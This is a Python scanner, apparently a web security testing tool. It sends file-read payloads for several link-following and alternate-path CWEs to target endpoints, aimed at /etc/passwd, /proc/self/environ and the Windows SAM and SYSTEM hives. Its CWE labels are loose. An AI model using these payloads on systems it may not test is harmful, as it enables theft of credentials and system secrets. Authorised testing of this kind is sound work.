#!/usr/bin/env python3
# link_following_tests.py
# Tests pour CWE-59, CWE-61, CWE-65 - Link Following

import requests
import os
import tempfile
from urllib.parse import urljoin

class LinkFollowingTester:
    def __init__(self, base_url, session_cookie=None):
        self.base_url = base_url
        self.session = requests.Session()
        if session_cookie:
            self.session.headers.update({'Cookie': session_cookie})
    
    def test_cwe_59_improper_link_resolution(self, endpoints):
        """CWE-59: Improper Link Resolution Before File Access"""
        print("\n[🔍] CWE-59: Improper Link Resolution Tests")
        print("=" * 50)
        
        # Test payloads for symbolic link following
        payloads = [
            "/tmp/symlink_to_etc_passwd",
            "/var/www/html/symlink_to_sensitive",
            "/dev/shm/symlink_to_config",
            "symlink_to_etc_passwd",
            "../../tmp/symlink_to_etc_passwd"
        ]
        
        results = []
        for endpoint in endpoints:
            for payload in payloads:
                test_url = f"{self.base_url}{endpoint}{payload}"
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        content = response.text[:500]
                        if any(indicator in content.lower() for indicator in ['root:x:0:0', 'localhost', 'database', 'password']):
                            results.append({
                                'endpoint': endpoint,
                                'payload': payload,
                                'status': 'VULNERABLE',
                                'evidence': 'Symbolic link following successful'
                            })
                            print(f"❌ {test_url} -> VULNERABLE")
                        else:
                            print(f"✅ {test_url} -> SECURED")
                    else:
                        print(f"ℹ️  {test_url} -> HTTP {response.status_code}")
                except Exception as e:
                    print(f"⚠️  {test_url} -> ERROR: {str(e)[:50]}")
        
        return results
    
    def test_cwe_61_unix_symlink_following(self, endpoints):
        """CWE-61: UNIX Symbolic Link (Symlink) Following"""
        print("\n[🔍] CWE-61: UNIX Symbolic Link Following Tests")
        print("=" * 50)
        
        # Unix-specific symlink payloads
        payloads = [
            "/proc/self/fd/0",
            "/proc/self/environ",
            "/proc/self/cmdline",
            "/proc/self/mounts",
            "/proc/version",
            "/proc/meminfo"
        ]
        
        results = []
        for endpoint in endpoints:
            for payload in payloads:
                test_url = f"{self.base_url}{endpoint}{payload}"
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        content = response.text[:500]
                        if any(indicator in content.lower() for indicator in ['path=', 'user=', 'home=', 'root=']):
                            results.append({
                                'endpoint': endpoint,
                                'payload': payload,
                                'status': 'VULNERABLE',
                                'evidence': 'Unix symlink following successful'
                            })
                            print(f"❌ {test_url} -> VULNERABLE")
                        else:
                            print(f"✅ {test_url} -> SECURED")
                    else:
                        print(f"ℹ️  {test_url} -> HTTP {response.status_code}")
                except Exception as e:
                    print(f"⚠️  {test_url} -> ERROR: {str(e)[:50]}")
        
        return results
    
    def test_cwe_65_windows_hard_link(self, endpoints):
        """CWE-65: Windows Hard Link"""
        print("\n[🔍] CWE-65: Windows Hard Link Tests")
        print("=" * 50)
        
        # Windows-specific hard link payloads
        payloads = [
            "C:\\Windows\\System32\\drivers\\etc\\hosts",
            "C:\\Windows\\System32\\config\\SAM",
            "C:\\Windows\\System32\\config\\SYSTEM",
            "C:\\boot.ini",
            "C:\\Windows\\win.ini",
            "C:\\Windows\\System32\\LogFiles\\W3SVC1\\"
        ]
        
        results = []
        for endpoint in endpoints:
            for payload in payloads:
                test_url = f"{self.base_url}{endpoint}{payload}"
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        content = response.text[:500]
                        if any(indicator in content.lower() for indicator in ['localhost', 'for 16-bit', '[boot loader]', 'fonts']):
                            results.append({
                                'endpoint': endpoint,
                                'payload': payload,
                                'status': 'VULNERABLE',
                                'evidence': 'Windows hard link access successful'
                            })
                            print(f"❌ {test_url} -> VULNERABLE")
                        else:
                            print(f"✅ {test_url} -> SECURED")
                    else:
                        print(f"ℹ️  {test_url} -> HTTP {response.status_code}")
                except Exception as e:
                    print(f"⚠️  {test_url} -> ERROR: {str(e)[:50]}")
        
        return results
    
    def test_cwe_424_improper_alternate_path(self, endpoints):
        """CWE-424: Improper Protection of Alternate Path"""
        print("\n[🔍] CWE-424: Improper Protection of Alternate Path Tests")
        print("=" * 50)
        
        # Alternate path payloads
        payloads = [
            "/./etc/passwd",
            "/etc/./passwd",
            "/etc/passwd/.",
            "/etc/passwd/./",
            "/./windows/system32/drivers/etc/hosts",
            "/windows/./system32/drivers/etc/hosts"
        ]
        
        results = []
        for endpoint in endpoints:
            for payload in payloads:
                test_url = f"{self.base_url}{endpoint}{payload}"
                try:
                    response = self.session.get(test_url, timeout=5)
                    if response.status_code == 200:
                        content = response.text[:500]
                        if any(indicator in content.lower() for indicator in ['root:x:0:0', 'localhost', '# windows']):
                            results.append({
                                'endpoint': endpoint,
                                'payload': payload,
                                'status': 'VULNERABLE',
                                'evidence': 'Alternate path access successful'
                            })
                            print(f"❌ {test_url} -> VULNERABLE")
                        else:
                            print(f"✅ {test_url} -> SECURED")
                    else:
                        print(f"ℹ️  {test_url} -> HTTP {response.status_code}")
                except Exception as e:
                    print(f"⚠️  {test_url} -> ERROR: {str(e)[:50]}")
        
        return results
